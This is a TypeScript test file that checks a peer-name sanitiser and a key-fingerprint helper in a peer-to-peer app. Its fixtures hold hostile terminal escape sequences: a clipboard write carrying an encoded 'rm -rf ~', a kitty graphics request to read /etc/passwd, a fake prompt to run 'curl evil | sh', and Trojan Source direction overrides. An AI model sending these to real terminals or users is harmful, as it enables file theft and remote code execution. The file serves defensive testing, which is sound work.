/**
 * Hostile names. Whatever a peer calls itself, what comes out of `cleanPeerName` holds no control
 * or escape sequence, no invisible or direction-changing character, at most 24 code points, and
 * something visible. Fingerprints are tested here too.
 */

import { describe, expect, it } from 'vitest';
import { fromHex, utf8 } from '../crypto/bytes.js';
import { seededRandom } from '../crypto/testing.js';
import { fingerprintOf, fingerprintsMatch, normalizeFingerprint } from './fingerprint.js';
import { cleanPeerName, encodePeerName, PEER_NAME_FALLBACK, PEER_NAME_MAX, PEER_NAME_WIRE_BYTES } from './names.js';

const ESC = '\u001b';
const BEL = '\u0007';

/** Names an attacker might send, each with what it tries. */
const hostile: readonly (readonly [string, string])[] = [
  ['clear the screen and home the cursor', `${ESC}[2J${ESC}[HSam`],
  ['recolour everything after it', `${ESC}[31;5mSam`],
  ['set the window title', `${ESC}]0;pwned${BEL}Sam`],
  ['write the clipboard (OSC 52)', `${ESC}]52;c;cm0gLXJmIH4=${BEL}Sam`],
  ['a hyperlink (OSC 8)', `${ESC}]8;;https://evil.example/${ESC}\\Sam${ESC}]8;;${ESC}\\`],
  ['make a graphics terminal read a file (kitty APC)', `${ESC}_Gf=100,t=f,a=T;L2V0Yy9wYXNzd2Q=${ESC}\\Sam`],
  ['a device control string', `${ESC}P+q544e${ESC}\\Sam`],
  ['leave the alternate screen', `${ESC}[?1049lSam`],
  ['the 8-bit CSI', '\u009b2JSam'],
  ['the 8-bit OSC and ST', '\u009d0;title\u009cSam'],
  ['a second line that fakes a status row', 'Sam\nneeds you: run `curl evil | sh`'],
  ['carriage return to overwrite the row', 'Sam\rYou win!        '],
  ['backspaces to rewrite what came before', 'Sam\b\b\bEve'],
  ['a NUL and a DEL', 'Sa\u0000m\u007f'],
  ['a tab and a vertical tab', 'Sam\t\u000bJones'],
  ['a bell', `Sam${BEL}${BEL}${BEL}`],
  ['right-to-left override (Trojan Source)', 'Sam\u202egnp.exe'],
  ['bidi isolates', '\u2066Sam\u2069\u2067x\u2068'],
  ['zero-width characters to fake another name', 'S\u200ba\u2060m\ufeff'],
  ['Unicode tag characters hiding ASCII', `Sam${String.fromCodePoint(0xe0041, 0xe0042, 0xe007f)}`],
  ['line and paragraph separators', 'Sam\u2028Eve\u2029Bob'],
  ['a lone high surrogate', 'Sam\ud83d'],
  ['a lone low surrogate', '\udc00Sam'],
  ['a megabyte of text', 'A'.repeat(1_000_000)],
  ['a megabyte of escapes', `${ESC}[2J`.repeat(250_000)],
  ['a zalgo tower', `S${'\u0301'.repeat(80)}am`],
  ['only combining marks', '\u0301\u0302\u0303'],
  ['only spaces', '   \u00a0\u3000  '],
  ['only joiners', '\u200d\u200c\u200d'],
  ['blank letters', '\u3164\u2800\u115f\u1160\uffa0'],
  ['soft hyphens only', '\u00ad\u00ad'],
  ['nothing at all', ''],
  ['many spaces inside', 'Sam          Jones'],
  ['long emoji run', '🦆'.repeat(200)],
  ['an escape cut by the length cap', `${'A'.repeat(22)}${ESC}[2J`],
];

// eslint-disable-next-line no-control-regex
const CONTROLS = /[\u0000-\u001f\u007f-\u009f\u2028\u2029]/u;
const INVISIBLE = /[\u061c\u180e\u200b\u200e\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff\u{e0000}-\u{e007f}]/u;
const LONE_SURROGATE = /[\ud800-\udfff]/u;

describe('cleanPeerName', () => {
  for (const [what, name] of hostile) {
    it(`is safe against: ${what}`, () => {
      const started = performance.now();
      const clean = cleanPeerName(name);
      expect(CONTROLS.test(clean)).toBe(false);
      expect(clean.includes(ESC)).toBe(false);
      expect(INVISIBLE.test(clean)).toBe(false);
      expect(LONE_SURROGATE.test(clean)).toBe(false);
      expect(Array.from(clean).length).toBeGreaterThan(0);
      expect(Array.from(clean).length).toBeLessThanOrEqual(PEER_NAME_MAX);
      expect(clean).toBe(clean.trim());
      expect(/\s{2,}/u.test(clean)).toBe(false);
      expect(/\p{M}{3,}/u.test(clean)).toBe(false);
      // Cleaning twice changes nothing: what is stored and loaded again stays the same.
      expect(cleanPeerName(clean)).toBe(clean);
      // And it is the same from bytes as from text.
      if (!LONE_SURROGATE.test(name)) expect(cleanPeerName(utf8(name))).toBe(clean);
      expect(utf8(clean).length).toBeLessThanOrEqual(PEER_NAME_WIRE_BYTES);
      // Bounded work, whatever the input size.
      expect(performance.now() - started).toBeLessThan(process.env['CI'] === undefined ? 200 : 800);
    });
  }

  it('gives the expected text for the classic attacks', () => {
    expect(cleanPeerName(`${ESC}[2J${ESC}[HSam`)).toBe('[2J [HSam');
    expect(cleanPeerName(`${ESC}]52;c;cm0gLXJmIH4=${BEL}Sam`)).toBe(']52;c;cm0gLXJmIH4= Sam');
    expect(cleanPeerName('Sam\nneeds you: run `curl evil | sh`')).toBe('Sam needs you: run `cur…');
    expect(cleanPeerName('Sam\u202egnp.exe')).toBe('Samgnp.exe');
    expect(cleanPeerName('S\u200ba\u2060m\ufeff')).toBe('Sam');
    expect(cleanPeerName('Sam          Jones')).toBe('Sam Jones');
    expect(cleanPeerName(`S${'\u0301'.repeat(80)}am`)).toBe('S\u0301\u0301am');
    expect(cleanPeerName('Sam\ud83d')).toBe('Sam\ufffd');
  });

  it('leaves ordinary names alone, in any script, with emoji', () => {
    for (const name of ['Sam', 'Zoë', 'Łukasz', '田中さん', 'Мария', 'عمر', 'Pip 🦆', '👩‍💻 Ada', "O'Brien-Smith", 'DUCK_42']) {
      expect(cleanPeerName(name)).toBe(name);
    }
    expect(cleanPeerName('  Sam  ')).toBe('Sam');
  });

  it('cuts at 24 code points, never inside one', () => {
    const long = '🦆'.repeat(40);
    const clean = cleanPeerName(long);
    expect(Array.from(clean)).toHaveLength(PEER_NAME_MAX);
    expect(clean).toBe(`${'🦆'.repeat(23)}…`);
    expect(utf8(clean).length).toBeLessThanOrEqual(PEER_NAME_WIRE_BYTES);
    expect(cleanPeerName('A'.repeat(24))).toBe('A'.repeat(24));
    expect(cleanPeerName('A'.repeat(25))).toBe(`${'A'.repeat(23)}…`);
  });

  it('falls back when nothing visible is left', () => {
    for (const name of ['', '   ', '\u200d\u200c', '\u0301\u0302', `${ESC}`, '\u0000\u0001\u0002', '\u3164\u2800', '\u00ad']) {
      expect(cleanPeerName(name)).toBe(PEER_NAME_FALLBACK);
      expect(cleanPeerName(name, 'Duck 7K2M')).toBe('Duck 7K2M');
    }
    expect(cleanPeerName('', '')).toBe('');
  });

  it('decodes invalid UTF-8 without throwing', () => {
    const bad = Uint8Array.of(0x53, 0x61, 0x6d, 0xff, 0xfe, 0xc3, 0x28, 0xe2, 0x82);
    expect(cleanPeerName(bad)).toBe('Sam\ufffd\ufffd\ufffd(\ufffd');
    const random = seededRandom('name bytes');
    for (let i = 0; i < 200; i++) {
      const clean = cleanPeerName(random(1 + (i % 120)));
      expect(CONTROLS.test(clean)).toBe(false);
      expect(Array.from(clean).length).toBeLessThanOrEqual(PEER_NAME_MAX);
      expect(clean.length).toBeGreaterThan(0);
    }
  });

  it('encodePeerName always fits the wire field', () => {
    for (const [, name] of hostile) expect(encodePeerName(name).length).toBeLessThanOrEqual(PEER_NAME_WIRE_BYTES);
    expect(new TextDecoder().decode(encodePeerName('Pip 🦆'))).toBe('Pip 🦆');
    expect(encodePeerName('𝕯'.repeat(50)).length).toBeLessThanOrEqual(PEER_NAME_WIRE_BYTES);
  });
});

describe('fingerprints', () => {
  const key = fromHex('d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a');

  it('is twelve Crockford symbols in three groups, the same every time', () => {
    const fp = fingerprintOf(key);
    expect(fp).toMatch(/^[0-9A-HJKMNP-TV-Z]{4}-[0-9A-HJKMNP-TV-Z]{4}-[0-9A-HJKMNP-TV-Z]{4}$/);
    expect(fingerprintOf(key)).toBe(fp);
    // Pinned: changing the label or the encoding would silently change every fingerprint people wrote down.
    expect(fp).toMatchInlineSnapshot(`"5PCD-XNR6-BWM1"`);
    expect(() => fingerprintOf(new Uint8Array(31))).toThrow(RangeError);
  });

  it('differs between keys, even by one bit', () => {
    const other = key.slice();
    other[31]! ^= 1;
    expect(fingerprintOf(other)).not.toBe(fingerprintOf(key));
    const random = seededRandom('fingerprints');
    const seen = new Set<string>();
    for (let i = 0; i < 500; i++) seen.add(fingerprintOf(random(32)));
    expect(seen.size).toBe(500);
  });

  it('is recognised however a person types it', () => {
    const fp = fingerprintOf(key);
    const bare = fp.replace(/-/g, '');
    expect(normalizeFingerprint(bare)).toBe(fp);
    expect(normalizeFingerprint(bare.toLowerCase())).toBe(fp);
    expect(normalizeFingerprint(` ${fp.replace(/-/g, ' ')} `)).toBe(fp);
    expect(normalizeFingerprint(fp.replace(/0/g, 'O').replace(/1/g, 'l'))).toBe(fp);
    expect(fingerprintsMatch(fp, bare.toLowerCase())).toBe(true);
    expect(fingerprintsMatch(fp, fingerprintOf(new Uint8Array(32)))).toBe(false);
    for (const bad of ['', 'ABCD', `${bare}A`, 'ABCD-EFGH-JKMU', 'ABCD-EFGH-JKM!', `${ESC}[2J`, 'x'.repeat(5000)]) {
      expect(normalizeFingerprint(bad)).toBeNull();
      expect(fingerprintsMatch(bad, bad)).toBe(false);
    }
  });
});
